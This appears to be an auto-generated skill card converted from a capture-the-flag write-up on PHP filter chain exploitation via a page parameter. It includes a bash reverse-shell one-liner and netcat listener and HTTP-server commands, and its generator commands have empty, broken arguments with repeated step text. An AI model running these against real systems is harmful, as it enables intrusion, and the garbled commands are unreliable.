---
id: challenge-php-filters-chain-223e62
name: php filters chain
description: PHP Filter Chain Generator is available so we can use it. We only have to do is paste the above generated payload to /?page=.
category: pwn
triggers: [php filters chain, general, unknown, php, filters, chain]
tools: [curl, netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-54dce8b9f86a
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# php filters chain

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-54dce8b9f86a.json` (`TECH-44F48EAC86F0202A`)
**Source validation:** `imported`

## When to use

- php filters chain
- general
- Unknown

## Steps

### 1. Exploitation

PHP Filter Chain Generator is available so we can use it. We only have to do is paste the above generated payload to /?page=.

```bash
python3 php_filter_chain_generator.py --chain ''
```

### 2. Reverse Shell

First create a shell script named "revshell" in local machine. Then create a chain using a generator. Replace the ip address with your own. We need to start a web server that hosts the shell script, and also start a listener for receiving the reverse connection. Now access to /?page=. We can get a shell.

```bash
bash -i >& /dev/tcp/{target_ip}/4444 0>&1
```

### 3. Reverse Shell (command 2)

First create a shell script named "revshell" in local machine. Then create a chain using a generator. Replace the ip address with your own. We need to start a web server that hosts the shell script, and also start a listener for receiving the reverse connection. Now access to /?page=. We can get a shell.

```bash
# `` is a shorthand for ``
python3 php_filter_chain_generator.py --chain ''
```

### 4. Reverse Shell (command 3)

First create a shell script named "revshell" in local machine. Then create a chain using a generator. Replace the ip address with your own. We need to start a web server that hosts the shell script, and also start a listener for receiving the reverse connection. Now access to /?page=. We can get a shell.

```bash
# terminal 1
sudo python3 -m http.server 80

# terminal 2
nc -lvnp 4444
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
